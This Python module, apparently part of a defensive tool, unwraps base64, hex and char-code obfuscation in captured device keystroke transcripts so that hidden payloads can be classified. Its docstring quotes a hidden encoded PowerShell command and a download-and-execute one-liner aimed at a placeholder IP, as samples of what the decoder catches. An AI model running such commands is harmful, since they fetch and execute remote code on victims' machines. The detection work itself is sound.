"""M5 -- unwrap the obfuscation a payload hides behind.

M4 can already tell you a device typed `powershell -w hidden -enc aQBlAHgA...`
and that encoding a command is suspicious. That is the question half-answered.
The operator's actual question is *what did it say*, and the answer is sitting
right there in the transcript, encoded rather than encrypted -- it has to be,
because the victim's own shell has to decode it without a key.

So we decode it, and then re-run the intent rules over what comes out. A
payload whose outer layer is unreadable and whose inner layer says
`iex(iwr http://192.0.2.1/a.ps1)` is not "suspicious encoding"; it is a
remote-code-execution attempt, and the report should say so.

Two rules keep this honest:

  * Every decode is checked for *plausibility* before it is believed. Any
    long alphanumeric run is valid base64 of something, and a serial number
    that happens to decode to nine bytes of binary is not a hidden payload.
    Only results that look like text are reported.
  * Depth and size are capped. The input is attacker-controlled and the
    decoders recurse.
"""

import base64
import binascii
import re
from dataclasses import dataclass

# A decoded layer must be at least this fraction printable to be believed.
PRINTABLE_RATIO = 0.90
# Below this many characters, a "decoded" result is as likely to be an
# accident as a payload.
MIN_PLAUSIBLE = 8
# Obfuscation nests -- base64 inside base64 is a standard evasion -- but not
# forever, and the input is hostile.
MAX_DEPTH = 4
MAX_DECODED = 16384


@dataclass(slots=True)
class Layer:
    """One successful decode: what hid it, and what was underneath."""

    method: str          # "base64/utf-16le", "base64/utf-8", "hex", "char-codes"
    encoded: str         # the blob as it appeared, truncated for display
    decoded: str         # what it turned into
    depth: int = 1       # 1 = found in the typed text, 2 = inside layer 1

    @property
    def summary(self) -> str:
        return f"{self.method} ({len(self.decoded)} chars)"

    def to_dict(self) -> dict:
        return {"method": self.method, "encoded": self.encoded[:120],
                "decoded": self.decoded, "depth": self.depth}


def _plausible(text: str) -> bool:
    """Does this look like something a human or a shell would read?

    The gate that stops us reporting noise. Base64 will happily decode any
    sufficiently long alphanumeric string into bytes; almost all of those
    bytes are not text.
    """
    if len(text) < MIN_PLAUSIBLE:
        return False
    printable = sum(1 for c in text if c == "\n" or c == "\t" or 0x20 <= ord(c) < 0x7F)
    return printable / len(text) >= PRINTABLE_RATIO


# -- individual decoders ----------------------------------------------------
# Base64 run. Length >= 16 because shorter runs are overwhelmingly ordinary
# words, and every one we try costs a plausibility check.
_B64 = re.compile(r"[A-Za-z0-9+/]{16,}={0,2}")
# \x41 style, and 0x41,0x42 style.
_HEX_ESCAPE = re.compile(r"(?:\\x[0-9a-fA-F]{2}){4,}")
_HEX_LIST = re.compile(r"(?:0x[0-9a-fA-F]{2}[,\s]+){3,}0x[0-9a-fA-F]{2}")
# PowerShell [char]105+[char]101, and Python chr(105)+chr(101).
_CHAR_CODES = re.compile(r"(?:(?:\[char\]|chr\()\s*(\d{1,3})\s*\)?[+,\s]*){4,}",
                         re.IGNORECASE)
_CHAR_CODE_ONE = re.compile(r"(?:\[char\]|chr\()\s*(\d{1,3})", re.IGNORECASE)


def _try_base64(blob: str) -> list[Layer]:
    """Decode a base64 run as both UTF-16LE and UTF-8.

    UTF-16LE first and separately, because that is what PowerShell's
    `-EncodedCommand` uses -- it is the single most common encoded payload on
    Windows, and decoding it as UTF-8 yields text interleaved with NULs that
    fails the plausibility check for the wrong reason.
    """
    padded = blob + "=" * (-len(blob) % 4)
    try:
        raw = base64.b64decode(padded, validate=True)
    except (binascii.Error, ValueError):
        return []
    if not raw or len(raw) > MAX_DECODED:
        return []

    out: list[Layer] = []
    # UTF-16LE text has a NUL in every other byte; that is the fingerprint.
    if len(raw) >= 4 and raw[1::2].count(0) > len(raw) // 4:
        try:
            text = raw.decode("utf-16-le")
        except UnicodeDecodeError:
            text = ""
        if text and _plausible(text):
            out.append(Layer("base64/utf-16le", blob, text))
            return out

    try:
        text = raw.decode("utf-8")
    except UnicodeDecodeError:
        return out
    if _plausible(text):
        out.append(Layer("base64/utf-8", blob, text))
    return out


def _try_hex(text: str) -> list[Layer]:
    out: list[Layer] = []
    for match in _HEX_ESCAPE.finditer(text):
        blob = match.group(0)
        try:
            decoded = bytes.fromhex(blob.replace("\\x", "")).decode("utf-8")
        except (ValueError, UnicodeDecodeError):
            continue
        if _plausible(decoded):
            out.append(Layer("hex", blob, decoded))
    for match in _HEX_LIST.finditer(text):
        blob = match.group(0)
        try:
            decoded = bytes(int(b, 16) for b in re.findall(r"0x([0-9a-fA-F]{2})", blob)).decode("utf-8")
        except (ValueError, UnicodeDecodeError):
            continue
        if _plausible(decoded):
            out.append(Layer("hex", blob, decoded))
    return out


def _try_char_codes(text: str) -> list[Layer]:
    out: list[Layer] = []
    for match in _CHAR_CODES.finditer(text):
        blob = match.group(0)
        codes = [int(c) for c in _CHAR_CODE_ONE.findall(blob)]
        if not all(0 < c < 0x110000 for c in codes):
            continue
        decoded = "".join(chr(c) for c in codes)
        if _plausible(decoded):
            out.append(Layer("char-codes", blob, decoded))
    return out


def _one_pass(text: str) -> list[Layer]:
    layers: list[Layer] = []
    for match in _B64.finditer(text):
        layers.extend(_try_base64(match.group(0)))
    layers.extend(_try_hex(text))
    layers.extend(_try_char_codes(text))
    return layers


def unwrap(text: str, max_depth: int = MAX_DEPTH) -> list[Layer]:
    """Peel every layer of encoding off a payload, outermost first.

    Recurses, because nesting a base64 blob inside another is a standard
    evasion against tools that only look once.
    """
    found: list[Layer] = []
    seen: set[str] = set()
    frontier = [(text, 1)]

    while frontier:
        current, depth = frontier.pop(0)
        if depth > max_depth:
            continue
        for layer in _one_pass(current):
            if layer.decoded in seen:
                continue
            seen.add(layer.decoded)
            layer.depth = depth
            found.append(layer)
            frontier.append((layer.decoded, depth + 1))
    return found
